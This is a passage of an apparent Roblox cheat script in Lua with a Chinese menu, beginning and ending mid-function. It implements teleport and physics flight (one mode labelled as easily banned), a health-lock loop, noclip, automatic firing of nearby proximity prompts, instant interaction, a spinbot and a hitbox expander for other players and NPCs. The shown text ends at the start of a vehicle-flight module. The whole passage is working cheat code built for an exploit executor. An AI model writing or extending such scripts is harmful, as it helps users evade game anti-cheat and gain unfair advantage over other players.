    flyConfig.hum:ChangeState(Enum.HumanoidStateType.Climbing)
    flyConfig.microStepConn = task.spawn(microStepLoop)
    flyConfig.healthLockConn = task.spawn(healthLockLoop)
    flyConfig.diedConn = flyConfig.hum.Died:Connect(onDied)
    updateQuickButtonView()
    if flightToggle and type(flightToggle.SetState) == "function" then
        flightToggle:SetState(true)
    end
end

function stopWarpFly()
    flyConfig.isWarpFlying = false
    clearFlyRes()
    updateQuickButtonView()
    if flightToggle and type(flightToggle.SetState) == "function" and not _G.FlyConfig.flying then
        flightToggle:SetState(false)
    end
end

function startBodyFly()
    if _G.FlyConfig.flying then return end

    if flyConfig.isWarpFlying then
        stopWarpFly()
    end
    _G.FlyConfig.flyToggle = true
    _G.FlyModule.setupFly()
    updateQuickButtonView()
    if flightToggle and type(flightToggle.SetState) == "function" then
        flightToggle:SetState(true)
    end
end

function stopBodyFly()
    _G.FlyConfig.flyToggle = false
    _G.FlyModule.cleanUp()
    updateQuickButtonView()
    if flightToggle and type(flightToggle.SetState) == "function" and not flyConfig.isWarpFlying then
        flightToggle:SetState(false)
    end
end

function startFlight()
    if flyConfig.flightMode == "传送" then
        startWarpFly()
    else
        startBodyFly()
    end
end

function stopFlight()
    if flyConfig.flightMode == "传送" then
        stopWarpFly()
    else
        stopBodyFly()
    end
end

function updateQuickButtonView()
    if not quickButton then return end
    if flyConfig.isWarpFlying or _G.FlyConfig.flying then
        quickButton.Text = "飞行: 开"
        quickButton.TextColor3 = Color3.fromRGB(0, 255, 0)
    else
        quickButton.Text = "飞行: 关"
        quickButton.TextColor3 = Color3.fromRGB(255, 0, 0)
    end
end

local function getRainbowColor()
    local hue = tick() % 5 / 5
    return Color3.fromHSV(hue, 1, 1)
end

local function startRainbowAnimation()
    if rainbowConnection then
        rainbowConnection:Disconnect()
        rainbowConnection = nil
    end

    if not quickButton then return end
    local stroke = quickButton:FindFirstChild("RainbowStroke")
    if not stroke then return end
    rainbowConnection = RunService.RenderStepped:Connect(function()
        if not stroke or not stroke.Parent then
            if rainbowConnection then
                rainbowConnection:Disconnect()
                rainbowConnection = nil
            end
            return
        end
        local hue = tick() % 5 / 5
        stroke.Color = Color3.fromHSV(hue, 1, 1)
    end)
end

function destroyQuickSwitch()
    if rainbowConnection then
        rainbowConnection:Disconnect()
        rainbowConnection = nil
    end

    if quickGui then
        quickGui:Destroy()
        quickGui = nil
        quickButton = nil
    end
end

function createQuickSwitch()
    destroyQuickSwitch()
    if not flyConfig.showQuickSwitch then return end
    quickGui = Instance.new("ScreenGui")
    quickGui.Name = "FlightQuickSwitch"
    quickGui.ResetOnSpawn = false
    quickGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
    quickGui.Parent = game:GetService("CoreGui")
    quickButton = Instance.new("TextButton")
    quickButton.Name = "FlightButton"
    quickButton.Size = UDim2.new(0, 80, 0, 35)
    quickButton.Position = flyConfig.savedQuickPosition
    quickButton.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
    quickButton.BackgroundTransparency = 0.4
    quickButton.BorderSizePixel = 0
    quickButton.Font = Enum.Font.GothamSemibold
    quickButton.TextSize = 12
    quickButton.TextWrapped = true
    quickButton.Parent = quickGui
    if flyConfig.lockQuickSwitch then
        quickButton.Active = false
        quickButton.Draggable = false
        quickButton.Selectable = false
    else
        quickButton.Active = true
        quickButton.Draggable = true
        quickButton.Selectable = true
    end

    local buttonCorner = Instance.new("UICorner")
    buttonCorner.CornerRadius = UDim.new(0, 8)
    buttonCorner.Parent = quickButton
    local buttonStroke = Instance.new("UIStroke")
    buttonStroke.Name = "RainbowStroke"
    buttonStroke.Thickness = 1.5
    buttonStroke.Color = Color3.fromRGB(255, 0, 0)
    buttonStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
    buttonStroke.LineJoinMode = Enum.LineJoinMode.Round
    buttonStroke.Parent = quickButton
    updateQuickButtonView()
    startRainbowAnimation()
    quickButton.MouseButton1Click:Connect(function()
        if flyConfig.flightMode == "传送" then
            if flyConfig.isWarpFlying then
                stopWarpFly()
            else
                startWarpFly()
            end
        else
            if _G.FlyConfig.flying then
                stopBodyFly()
            else
                startBodyFly()
            end
        end
    end)

    quickButton:GetPropertyChangedSignal("Position"):Connect(function()
        if not flyConfig.lockQuickSwitch then
            flyConfig.savedQuickPosition = quickButton.Position
        end
    end)
end

function updateQuickSwitchLock()
    if not quickButton then return end
    if flyConfig.lockQuickSwitch then
        quickButton.Active = false
        quickButton.Draggable = false
        quickButton.Selectable = false
        quickButton.Position = flyConfig.savedQuickPosition
    else
        quickButton.Active = true
        quickButton.Draggable = true
        quickButton.Selectable = true
    end
end

local function bindCharacter()
    local char = lp.Character
    if char then
        flyConfig.hrp = char:FindFirstChild("HumanoidRootPart")
        flyConfig.hum = char:FindFirstChild("Humanoid")
        stopWarpFly()
        char.AncestryChanged:Connect(function(_, parent)
            if not parent then stopWarpFly() end
        end)
    else
        lp.CharacterAdded:Connect(function(char)
            flyConfig.hrp = char:WaitForChild("HumanoidRootPart")
            flyConfig.hum = char:WaitForChild("Humanoid")
            stopWarpFly()
            char.AncestryChanged:Connect(function(_, parent)
                if not parent then stopWarpFly() end
            end)
            if flyConfig.isWarpFlying then
                task.wait(0.5)
                startWarpFly()
            end
        end)
    end
end

bindCharacter()
flightToggle = about:Toggle({
    Title = "开启/关闭飞行",
    Default = false,
    Callback = function(v)
        if v then
            startFlight()
        else
            stopFlight()
        end
    end
})
about:Slider({
    Title = "设置飞行速度",
    Value = { Min = 1, Max = 1000, Default = 30 },
    Callback = function(v)
        flyConfig.flySpeed = v
        _G.FlyConfig.flySpeed = v

        if flyConfig.isWarpFlying then

        elseif _G.FlyConfig.flying then
            _G.FlyModule.cleanUp()
            _G.FlyModule.setupFly()
        end
    end
})
about:Dropdown({
    Title = "飞行模式",
    Values = {"传送", "物理[易封禁]"},
    Value = "传送",
    Callback = function(v)
        local wasFlying = flyConfig.isWarpFlying or _G.FlyConfig.flying

        flyConfig.flightMode = v
        updateQuickButtonView()

        if wasFlying then

            if flyConfig.isWarpFlying then
                stopWarpFly()
            end
            if _G.FlyConfig.flying then
                stopBodyFly()
            end

            startFlight()
        end
    end
})
about:Toggle({
    Title = "显示飞行悬浮窗",
    Default = false,
    Callback = function(v)
        flyConfig.showQuickSwitch = v
        if v then
            createQuickSwitch()
        else
            destroyQuickSwitch()
        end
    end
})
about:Toggle({
    Title = "锁定悬浮窗位置",
    Default = false,
    Callback = function(v)
        flyConfig.lockQuickSwitch = v
        updateQuickSwitchLock()
    end
})
lp.CharacterAdded:Connect(function()
    task.wait(0.5)
    if flyConfig.isWarpFlying then startWarpFly() end
    if _G.FlyConfig.flyToggle then _G.FlyModule.setupFly() end
end)

local noclipConnection = nil
about:Toggle({
    Title = "穿墙",
    Value = false,
    Callback = function(state)
        if state then
            if noclipConnection then
                noclipConnection:Disconnect()
                noclipConnection = nil
            end
            noclipConnection = game:GetService("RunService").Stepped:Connect(function()
                local character = game:GetService("Players").LocalPlayer.Character
                if character then
                    for _, v in pairs(character:GetChildren()) do
                        if v:IsA("BasePart") then
                            v.CanCollide = false
                        end
                    end
                end
            end)
        else
            if noclipConnection then
                noclipConnection:Disconnect()
                noclipConnection = nil
            end
            local character = game:GetService("Players").LocalPlayer.Character
            if character then
                for _, v in pairs(character:GetChildren()) do
                    if v:IsA("BasePart") then
                        v.CanCollide = true
                    end
                end
            end
        end
    end
})
about:Divider({ Title = "" })
about:Divider({ Title = "" })
about:Divider({ Title = "" })
about:Divider({ Title = "" })
about:Divider({ Title = "" })
about:Divider({ Title = "" })
    local InteractTab = DS:Tab({ Title = "互动", Icon = "hand" })
    local autoInteractEnabled  = false
    local autoInteractDistance = 10
    InteractTab:Input({
        Title = "互动距离",
        Value = "10",
        PlaceholderText = "输入距离(米)",
        ClearTextOnFocus = false,
        Callback = function(text)
            local dist = tonumber(text)
            if dist and dist > 0 then autoInteractDistance = dist end
        end
    })
    InteractTab:Toggle({
        Title = "自动互动",
        Value = false,
        Callback = function(state)
            autoInteractEnabled = state
            if state then
                task.spawn(function()
                    while autoInteractEnabled do
                        local character = lp.Character
                        if character and character:FindFirstChild("HumanoidRootPart") then
                            local playerPos = character.HumanoidRootPart.Position
                            for _, desc in ipairs(ws:GetDescendants()) do
                                if desc:IsA("ProximityPrompt") then
                                    local objPos = desc.Parent and desc.Parent:IsA("BasePart") and desc.Parent.Position
                                    if objPos then
                                        local dist = (playerPos - objPos).Magnitude
                                        if dist <= autoInteractDistance then fireproximityprompt(desc) end
                                    else
                                        fireproximityprompt(desc)
                                    end
                                end
                            end
                        end
                        task.wait(0.25)
                    end
                end)
            end
        end
    })
    InteractTab:Divider()
    run = function(func) func() end
run(function()
    local fastInteractEnabled   = false
    local customHoldDuration    = 0
    local promptAddedConnection = nil
    local promptList            = {}
    local cleanupTask           = nil

    local function cleanPromptList()
        local newList = {}
        for _, prompt in ipairs(promptList) do
            if prompt and prompt.Parent and prompt:IsA("ProximityPrompt") then
                table.insert(newList, prompt)
            end
        end
        promptList = newList
    end

    local function updateAllPrompts(duration)
        cleanPromptList()
        for _, prompt in ipairs(promptList) do
            if prompt and prompt.Parent then
                pcall(function() prompt.HoldDuration = duration end)
            end
        end
        for _, v in ipairs(ws:GetDescendants()) do
            if v:IsA("ProximityPrompt") then
                local found = false
                for _, existing in ipairs(promptList) do
                    if existing == v then
                        found = true
                        break
                    end
                end
                if not found then
                    table.insert(promptList, v)
                    pcall(function() v.HoldDuration = duration end)
                end
            end
        end
    end

    local function refreshAllPrompts()
        if not fastInteractEnabled then return end
        local duration = customHoldDuration
        cleanPromptList()
        for _, prompt in ipairs(promptList) do
            if prompt and prompt.Parent then
                pcall(function() prompt.HoldDuration = duration end)
            end
        end
        local allPrompts = ws:GetDescendants()
        for _, v in ipairs(allPrompts) do
            if v:IsA("ProximityPrompt") then
                local found = false
                for _, existing in ipairs(promptList) do
                    if existing == v then
                        found = true
                        break
                    end
                end
                if not found then
                    table.insert(promptList, v)
                    pcall(function() v.HoldDuration = duration end)
                else
                    pcall(function() v.HoldDuration = duration end)
                end
            end
        end
    end

    local function stopCleanupTask()
        if cleanupTask then
            task.cancel(cleanupTask)
            cleanupTask = nil
        end
    end

    local function startCleanupTask()
        stopCleanupTask()
        cleanupTask = task.spawn(function()
            while true do
                task.wait(1)
                if fastInteractEnabled then
                    cleanPromptList()
                end
            end
        end)
    end

    InteractTab:Input({
        Title = "互动时间",
        Value = "0",
        PlaceholderText = "输入秒数(0为瞬间)",
        ClearTextOnFocus = false,
        Callback = function(text)
            local dur = tonumber(text)
            if dur and dur >= 0 then
                customHoldDuration = dur
                if fastInteractEnabled then
                    refreshAllPrompts()
                end
            end
        end
    })
    InteractTab:Toggle({
        Title = "快速互动",
        Value = false,
        Callback = function(state)
            fastInteractEnabled = state
            if promptAddedConnection then
                promptAddedConnection:Disconnect()
                promptAddedConnection = nil
            end

            if state then
                refreshAllPrompts()
                startCleanupTask()
                promptAddedConnection = game:GetService("ProximityPromptService").PromptAdded:Connect(function(prompt)
                    if prompt and prompt:IsA("ProximityPrompt") then
                        pcall(function() prompt.HoldDuration = customHoldDuration end)
                        table.insert(promptList, prompt)
                    end
                end)
            else
                stopCleanupTask()
                for _, v in ipairs(ws:GetDescendants()) do
                    if v:IsA("ProximityPrompt") then
                        pcall(function() v.HoldDuration = 0.5 end)
                    end
                end
                promptList = {}
            end
        end
    })
    ws.DescendantAdded:Connect(function(desc)
        if fastInteractEnabled and desc:IsA("ProximityPrompt") then
            pcall(function() desc.HoldDuration = customHoldDuration end)
            table.insert(promptList, desc)
        end
    end)
end)

local WindUI = DS:Tab({ Title = "旋转", Icon = "cnm" })
local run = function(func) func() end

run(function()
    local Players    = game:GetService("Players")
    local RunService = game:GetService("RunService")

    local plr = Players.LocalPlayer

    local bin = {
        targetSpeed   = 10,
        currentSpeed  = 0,
        rampEnabled   = false,
        rampTime      = 1.5,
        progress      = 0,
        stopThreshold = 0.5,
        spinbotActive = false,
        mode = "传送旋转",
        direction = 1,
        axis = "Y",
        connection = nil,
        renderConn = nil,
        teleportConn = nil,
        visualAngle = 0,
        lastTime = 0,
    }

    local function getHRP()
        local char = plr.Character
        return char and char:FindFirstChild("HumanoidRootPart"),
               char and char:FindFirstChild("Humanoid")
    end

    local function makeRotationCF(angle)
        if bin.axis == "X" then
            return CFrame.Angles(angle, 0, 0)
        elseif bin.axis == "Y" then
            return CFrame.Angles(0, angle, 0)
        elseif bin.axis == "Z" then
            return CFrame.Angles(0, 0, angle)
        end
        return CFrame.identity
    end

    local function applyVisualRotation(root, angle)
        local base = CFrame.new(root.Position)
        if bin.axis == "X" then
            root.CFrame = base * CFrame.Angles(angle, 0, 0)
        elseif bin.axis == "Y" then
            root.CFrame = base * CFrame.Angles(0, angle, 0)
        elseif bin.axis == "Z" then
            root.CFrame = base * CFrame.Angles(0, 0, angle)
        end
    end

    local function stopTeleport()
        if bin.teleportConn then
            bin.teleportConn:Disconnect()
            bin.teleportConn = nil
        end
    end

    local function stopVisual()
        if bin.renderConn then
            bin.renderConn:Disconnect()
            bin.renderConn = nil
        end
        bin.visualAngle = 0
    end

    local function stopAll()
        stopTeleport()
        stopVisual()
        bin.visualAngle = 0
        local _, hum = getHRP()
        if hum then
            pcall(function()
                hum:ChangeState(Enum.HumanoidStateType.Running)
                hum.PlatformStand = false
                hum.AutoRotate = true
            end)
        end
    end

    local function startTeleport()
        stopTeleport()
        local hrp, hum = getHRP()
        if not hrp or not hum then return end
        bin.lastTime = tick()
        bin.visualAngle = 0
        hum.AutoRotate = false

        bin.teleportConn = RunService.Heartbeat:Connect(function()
            if not bin.spinbotActive or bin.mode ~= "传送旋转" then return end
            local hrp = getHRP()
            if not hrp then
                stopTeleport()
                return
            end
            local now = tick()
            local dt  = math.min(now - bin.lastTime, 0.1)
            bin.lastTime = now
            bin.visualAngle = (bin.visualAngle + bin.currentSpeed * bin.direction * dt) % (math.pi * 2)
            hrp.CFrame = CFrame.new(hrp.Position) * makeRotationCF(bin.visualAngle)
        end)
    end

    local function startVisual(char)
        stopVisual()
        bin.visualAngle = 0
        bin.renderConn = RunService.RenderStepped:Connect(function(dt)
            if not bin.spinbotActive or bin.mode ~= "视觉旋转" then return end
            local c = char
            if not c or not c.Parent then return end
            local root = c:FindFirstChild("HumanoidRootPart")
            if not root then return end
            bin.visualAngle = (bin.visualAngle + bin.currentSpeed * bin.direction * dt) % (math.pi * 2)
            applyVisualRotation(root, bin.visualAngle)
        end)
    end

    local function engage()
        local char = plr.Character
        if not char then return end
        local hum = char:FindFirstChildOfClass("Humanoid")
        local root = char:FindFirstChild("HumanoidRootPart")
        if not hum or not root then return end

        hum.AutoRotate = false
        if bin.mode == "传送旋转" then
            stopVisual()
            if not bin.teleportConn then
                startTeleport()
            end
        else
            stopTeleport()
            if not bin.renderConn then
                startVisual(char)
            end
        end
    end

    local function disengage()
        local char = plr.Character
        if not char then return end
        local hum = char:FindFirstChildOfClass("Humanoid")
        stopTeleport()
        stopVisual()
        if hum then hum.AutoRotate = true end
    end

    local function resetSpeedAndRebuild()
        if not bin.spinbotActive then return end
        bin.currentSpeed = 0
        bin.progress = 0
        local char = plr.Character
        local root = char and char:FindFirstChild("HumanoidRootPart")
        if not root then return end
        if bin.mode == "传送旋转" then
            stopVisual()
            stopTeleport()
            startTeleport()
        else
            stopTeleport()
            stopVisual()
            startVisual(char)
        end
    end

    RunService.Heartbeat:Connect(function(dt)
        if bin.rampEnabled then
            local goal = bin.spinbotActive and 1 or 0
            local step = dt / bin.rampTime
            if bin.progress < goal then
                bin.progress = math.min(bin.progress + step, goal)
            elseif bin.progress > goal then
                bin.progress = math.max(bin.progress - step, goal)
            end
            local eased = bin.progress * bin.progress
            bin.currentSpeed = bin.targetSpeed * eased
        else
            bin.currentSpeed = bin.spinbotActive and bin.targetSpeed or 0
            bin.progress = bin.spinbotActive and 1 or 0
        end

        if not bin.spinbotActive then
            if not bin.rampEnabled or bin.progress <= 0.01 then
                if bin.teleportConn or bin.renderConn then
                    disengage()
                end
            end
        end
    end)

    WindUI:Input({
        Title = "设置旋转速度",
        Value = "10",
        PlaceholderText = "输入旋转速度",
        Callback = function(Value)
            local n = tonumber(Value)
            if n and n == n and n ~= math.huge and n ~= -math.huge then
                bin.targetSpeed = n
            end
        end
    })

    WindUI:Dropdown({
        Title = "旋转模式",
        Values = {"传送旋转", "视觉旋转"},
        Value = "传送旋转",
        Callback = function(selected)
            if selected == bin.mode then return end
            bin.mode = selected
            resetSpeedAndRebuild()
        end
    })

    WindUI:Dropdown({
        Title = "旋转方向",
        Values = {"顺时针", "逆时针"},
        Value = "顺时针",
        Callback = function(selected)
            local newDir = (selected == "顺时针") and 1 or -1
            if newDir == bin.direction then return end
            bin.direction = newDir
            resetSpeedAndRebuild()
        end
    })

    WindUI:Dropdown({
        Title = "旋转轴向",
        Values = {"X 轴", "Y 轴", "Z 轴"},
        Value = "Y 轴",
        Callback = function(selected)
            local newAxis = "Y"
            if selected == "X 轴" then newAxis = "X"
            elseif selected == "Y 轴" then newAxis = "Y"
            elseif selected == "Z 轴" then newAxis = "Z" end
            if newAxis == bin.axis then return end
            bin.axis = newAxis
            resetSpeedAndRebuild()
        end
    })

    WindUI:Toggle({
        Title = "速度渐变",
        Value = false,
        Callback = function(state)
            bin.rampEnabled = state
            if not state then
                bin.progress = bin.spinbotActive and 1 or 0
                bin.currentSpeed = bin.spinbotActive and bin.targetSpeed or 0
            else
                if bin.targetSpeed ~= 0 then
                    bin.progress = math.sqrt(math.clamp(bin.currentSpeed / bin.targetSpeed, 0, 1))
                end
            end
        end
    })

    WindUI:Toggle({
        Title = "开启/关闭旋转",
        Value = false,
        Callback = function(state)
            bin.spinbotActive = state

            if state then
                if not bin.rampEnabled then
                    bin.currentSpeed = bin.targetSpeed
                    bin.progress = 1
                else
                    bin.progress = 0
                    bin.currentSpeed = 0
                end

                if not plr.Character then
                    task.spawn(function()
                        plr.CharacterAdded:Wait()
                        engage()
                    end)
                else
                    engage()
                end
            end
            if not state and not bin.rampEnabled then
                disengage()
            end

            if bin.connection then
                bin.connection:Disconnect()
                bin.connection = nil
            end
            if state then
                bin.connection = plr.CharacterAdded:Connect(function()
                    task.wait(0.5)
                    if not bin.spinbotActive then return end
                    bin.progress = bin.rampEnabled and 0 or 1
                    bin.currentSpeed = bin.rampEnabled and 0 or bin.targetSpeed
                    engage()
                end)
            end
        end
    })
end)
local about = DS:Tab({ Title = "范围", Icon = "bullseye" })
local run = function(func) func() end

run(function()
    local Players = game:GetService("Players")
    local RunService = game:GetService("RunService")
    local Workspace = game:GetService("Workspace")

    local HitboxConfig = {
        Size = 10,
        Transparency = 0.7,
        Active = false,
        TeamCheck = false,
        Color = "红色",
        Material = "霓虹",
        RainbowColor = false,
        CheckCorpses = false,
        ShowOutline = false,
        EnableCollision = false,
        GlowEffect = false,
        PulseEffect = false,
        AffectNPC = false,
        DefaultSize = Vector3.new(2, 2, 1),
        DefaultTransparency = 1,
        DefaultMaterial = "塑料",
        UpdateInterval = 0.1
    }

    local ColorMap = {
        ["红色"] = Color3.fromRGB(255, 0, 0),
        ["蓝色"] = Color3.fromRGB(0, 0, 255),
        ["黄色"] = Color3.fromRGB(255, 255, 0),
        ["绿色"] = Color3.fromRGB(0, 255, 0),
        ["青色"] = Color3.fromRGB(0, 255, 255),
        ["橙色"] = Color3.fromRGB(255, 165, 0),
        ["紫色"] = Color3.fromRGB(128, 0, 128),
        ["白色"] = Color3.fromRGB(255, 255, 255),
        ["黑色"] = Color3.fromRGB(0, 0, 0),
        ["彩虹色"] = Color3.fromRGB(255, 0, 0)
    }

    local MaterialMap = {
        ["霓虹"] = "Neon",
        ["塑料"] = "Plastic",
        ["木头"] = "Wood",
        ["石板"] = "Slate",
        ["混凝土"] = "Concrete",
        ["腐蚀金属"] = "CorrodedMetal",
        ["钻石板"] = "DiamondPlate",
        ["箔片"] = "Foil",
        ["草地"] = "Grass",
        ["冰"] = "Ice",
        ["大理石"] = "Marble",
        ["花岗岩"] = "Granite",
        ["砖块"] = "Brick",
        ["鹅卵石"] = "Pebble",
        ["沙子"] = "Sand",
        ["布料"] = "Fabric",
        ["光滑塑料"] = "SmoothPlastic",
        ["金属"] = "Metal",
        ["木板"] = "WoodPlanks",
        ["圆石"] = "Cobblestone"
    }

    local playerCharacters = {}
    local npcCharacters = {}
    local updateConnection = nil
    local updateTask = nil

    local function getRainbowColor()
        local hue = (tick() % 5) / 5
        return Color3.fromHSV(hue, 1, 1)
    end

    local function getPulseSize(baseSize)
        if not HitboxConfig.PulseEffect then
            return baseSize
        end
        local pulse = math.sin(tick() * 2) * 0.2 + 1
        return baseSize * pulse
    end

    local function isCorpse(character)
        local humanoid = character:FindFirstChildOfClass("Humanoid")
        return humanoid and humanoid.Health <= 0
    end

    local function resetCharacterHitbox(character)
        if not character then return end
        local rootPart = character:FindFirstChild("HumanoidRootPart")
        if not rootPart then return end
        rootPart.Size = HitboxConfig.DefaultSize
        rootPart.Transparency = HitboxConfig.DefaultTransparency
        rootPart.Material = Enum.Material[MaterialMap[HitboxConfig.DefaultMaterial] or "Plastic"]
        rootPart.CanCollide = true
        local highlight = rootPart:FindFirstChildOfClass("Highlight")
        if highlight then highlight:Destroy() end
        local light = rootPart:FindFirstChildOfClass("PointLight")
        if light then light:Destroy() end
    end

    local function applyHitboxToCharacter(character)
        if not character then return end
        local rootPart = character:FindFirstChild("HumanoidRootPart")
        if not rootPart then return end
        if not HitboxConfig.Active then
            resetCharacterHitbox(character)
            return
        end
        if HitboxConfig.CheckCorpses and isCorpse(character) then
            resetCharacterHitbox(character)
            return
        end
        local currentSize = getPulseSize(HitboxConfig.Size)
        rootPart.Size = Vector3.new(currentSize, currentSize, currentSize)
        rootPart.Transparency = HitboxConfig.Transparency
        rootPart.Material = Enum.Material[MaterialMap[HitboxConfig.Material] or "Neon"]
        rootPart.CanCollide = HitboxConfig.EnableCollision
        if HitboxConfig.RainbowColor then
            rootPart.Color = getRainbowColor()
        else
            rootPart.Color = ColorMap[HitboxConfig.Color] or Color3.fromRGB(255, 0, 0)
        end

        if HitboxConfig.ShowOutline then
            local highlight = rootPart:FindFirstChildOfClass("Highlight") or Instance.new("Highlight")
            highlight.FillTransparency = 1
            highlight.OutlineColor = rootPart.Color
            highlight.OutlineTransparency = HitboxConfig.Transparency
            highlight.Parent = rootPart
        else
            local highlight = rootPart:FindFirstChildOfClass("Highlight")
            if highlight then highlight:Destroy() end
        end

        if HitboxConfig.GlowEffect then
            local pointLight = rootPart:FindFirstChildOfClass("PointLight") or Instance.new("PointLight")
            pointLight.Brightness = 5
            pointLight.Range = 15
            pointLight.Color = rootPart.Color
            pointLight.Parent = rootPart
        else
            local pointLight = rootPart:FindFirstChildOfClass("PointLight")
            if pointLight then pointLight:Destroy() end
        end
    end

    local function updateAllHitboxes()
        for player, character in pairs(playerCharacters) do
            if player == Players.LocalPlayer then continue end
            if HitboxConfig.TeamCheck and player.Team == Players.LocalPlayer.Team then
                resetCharacterHitbox(character)
                continue
            end
            applyHitboxToCharacter(character)
        end
        if HitboxConfig.AffectNPC then
            for character, _ in pairs(npcCharacters) do
                if character and character.Parent then
                    applyHitboxToCharacter(character)
                end
            end
        end
    end

    local function resetAllHitboxes()
        for _, character in pairs(playerCharacters) do
            resetCharacterHitbox(character)
        end
        for character, _ in pairs(npcCharacters) do
            resetCharacterHitbox(character)
        end
    end

    local function scanForNPCs()
        for _, obj in ipairs(Workspace:GetDescendants()) do
            if obj:IsA("Model") and obj:FindFirstChildOfClass("Humanoid") then
                if not Players:GetPlayerFromCharacter(obj) then
                    npcCharacters[obj] = true
                end
            end
        end
        for char, _ in pairs(npcCharacters) do
            if not char or not char.Parent then
                npcCharacters[char] = nil
            end
        end
    end

    local function onCharacterAdded(player, character)
        playerCharacters[player] = character
        task.wait(0.1)
        if HitboxConfig.Active then
            applyHitboxToCharacter(character)
        end
    end

    local function onPlayerAdded(player)
        player.CharacterAdded:Connect(function(character)
            onCharacterAdded(player, character)
        end)
        if player.Character then
            task.spawn(onCharacterAdded, player, player.Character)
        end
    end

    for _, player in ipairs(Players:GetPlayers()) do
        task.spawn(onPlayerAdded, player)
    end
    Players.PlayerAdded:Connect(onPlayerAdded)
    Players.PlayerRemoving:Connect(function(player)
        playerCharacters[player] = nil
    end)

    task.spawn(function()
        while true do
            if HitboxConfig.AffectNPC then
                scanForNPCs()
            end
            task.wait(2)
        end
    end)

    local function startUpdateLoop()
        if updateConnection then
            updateConnection:Disconnect()
            updateConnection = nil
        end
        if updateTask then
            task.cancel(updateTask)
            updateTask = nil
        end

        if HitboxConfig.Active then
            updateConnection = RunService.Heartbeat:Connect(function()
                updateAllHitboxes()
                task.wait(HitboxConfig.UpdateInterval)
            end)
            updateAllHitboxes()
        else
            resetAllHitboxes()
        end
    end

    about:Toggle({
        Title = "开启/关闭范围",
        Default = false,
        Callback = function(state)
            HitboxConfig.Active = state
            startUpdateLoop()
        end
    })
    about:Input({
        Title = "范围大小设置",
        Value = "10",
        PlaceholderText = "输入数值",
        ClearTextOnFocus = false,
        Callback = function(value)
            local num = tonumber(value)
            if num and num > 0 then
                HitboxConfig.Size = num
                if HitboxConfig.Active then
                    updateAllHitboxes()
                end
            end
        end
    })
    about:Input({
        Title = "范围透明度设置(0-1)",
        Value = "0.7",
        PlaceholderText = "输入0-1",
        ClearTextOnFocus = false,
        Callback = function(value)
            local num = tonumber(value)
            if num and num >= 0 and num <= 1 then
                HitboxConfig.Transparency = num
                if HitboxConfig.Active then
                    updateAllHitboxes()
                end
            end
        end
    })
    about:Dropdown({
        Title = "选择范围颜色",
        Values = {"红色", "蓝色", "黄色", "绿色", "青色", "橙色", "紫色", "白色", "黑色", "彩虹色"},
        Value = "红色",
        Callback = function(value)
            if ColorMap[value] then
                HitboxConfig.Color = value
                HitboxConfig.RainbowColor = (value == "彩虹色")
                if HitboxConfig.Active then
                    updateAllHitboxes()
                end
            end
        end
    })
    about:Dropdown({
        Title = "选择范围材质",
        Values = {
            "霓虹", "塑料", "木头", "石板", "混凝土", "腐蚀金属",
            "钻石板", "箔片", "草地", "冰", "大理石", "花岗岩",
            "砖块", "鹅卵石", "沙子", "布料", "光滑塑料", "金属",
            "木板", "圆石"
        },
        Value = "霓虹",
        Callback = function(value)
            if MaterialMap[value] then
                HitboxConfig.Material = value
                if HitboxConfig.Active then
                    updateAllHitboxes()
                end
            end
        end
    })
    about:Toggle({
        Title = "NPC范围",
        Default = false,
        Callback = function(state)
            HitboxConfig.AffectNPC = state
            if state then
                scanForNPCs()
            end
            if HitboxConfig.Active then
                updateAllHitboxes()
            end
        end
    })
    about:Toggle({
        Title = "队伍检测",
        Default = false,
        Callback = function(state)
            HitboxConfig.TeamCheck = state
            if HitboxConfig.Active then
                updateAllHitboxes()
            end
        end
    })
    about:Toggle({
        Title = "活体检测",
        Default = false,
        Callback = function(state)
            HitboxConfig.CheckCorpses = state
            if HitboxConfig.Active then
                updateAllHitboxes()
            end
        end
    })
    about:Toggle({
        Title = "显示轮廓",
        Default = false,
        Callback = function(state)
            HitboxConfig.ShowOutline = state
            if HitboxConfig.Active then
                updateAllHitboxes()
            end
        end
    })
    about:Toggle({
        Title = "启用/禁用碰撞",
        Default = false,
        Callback = function(state)
            HitboxConfig.EnableCollision = state
            if HitboxConfig.Active then
                updateAllHitboxes()
            end
        end
    })
    about:Toggle({
        Title = "发光效果",
        Default = false,
        Callback = function(state)
            HitboxConfig.GlowEffect = state
            if HitboxConfig.Active then
                updateAllHitboxes()
            end
        end
    })
    about:Toggle({
        Title = "脉动效果",
        Default = false,
        Callback = function(state)
            HitboxConfig.PulseEffect = state
            if HitboxConfig.Active then
                updateAllHitboxes()
            end
        end
    })
end)
about:Divider({ Title = "" })
about:Divider({ Title = "" })
about:Divider({ Title = "" })
about:Divider({ Title = "" })
about:Divider({ Title = "" })
about:Divider({ Title = "" }) 
    local WindUI = DS:Tab({ Title = "飞车", Icon = "car" })
run = function(func) func() end

run(function()
    _G.FlightNoclipConfig = {
        Flight = {
            Speed = 30,
            Active = false,
            Mode = "传送",           
            LockOrientation = false, 

            MicroStepInterval = 0.001,
            MaxStepSize = 10,
            Connection = nil,

            BodyVelocity = nil,
            BodyGyro = nil,
            lastTime = 0
        }
    }
end)

run(function()
    _G.FlightNoclipServices = {
        Players = game:GetService("Players"),
        RunService = game:GetService("RunService"),
        Workspace = game:GetService("Workspace"),
        LocalPlayer = game:GetService("Players").LocalPlayer
    }
end)

run(function()
    local RunService = _G.FlightNoclipServices.RunService
    local LocalPlayer = _G.FlightNoclipServices.LocalPlayer
    local Workspace  = _G.FlightNoclipServices.Workspace
    local Flight     = _G.FlightNoclipConfig.Flight
    local flightConnection = nil

    local function getHRP()
        local character = LocalPlayer.Character
        return character and character:FindFirstChild("HumanoidRootPart"),
               character and character:FindFirstChild("Humanoid")
    end

    local function getTeleportRotation(hrp, camera)
        if Flight.LockOrientation then
            return camera.CFrame.Rotation
        end
        local look     = camera.CFrame.LookVector
        local flatLook = Vector3.new(look.X, 0, look.Z)
        if flatLook.Magnitude > 1e-3 then
            flatLook = flatLook.Unit
            return CFrame.lookAt(Vector3.zero, flatLook).Rotation
        end
        return hrp.CFrame.Rotation
    end

    local function updateFlightTeleport()
        if not Flight.Active then return end
        local hrp, hum = getHRP()
        local camera   = Workspace.CurrentCamera
        if not hrp or not camera then return end

        local now = tick()
        local dt  = math.min(now - Flight.lastTime, 0.1)
        Flight.lastTime = now

        local step      = camera.CFrame.LookVector * Flight.Speed * dt
        local targetPos = hrp.Position + step

        local currentPos = hrp.Position
        local remaining  = targetPos - currentPos
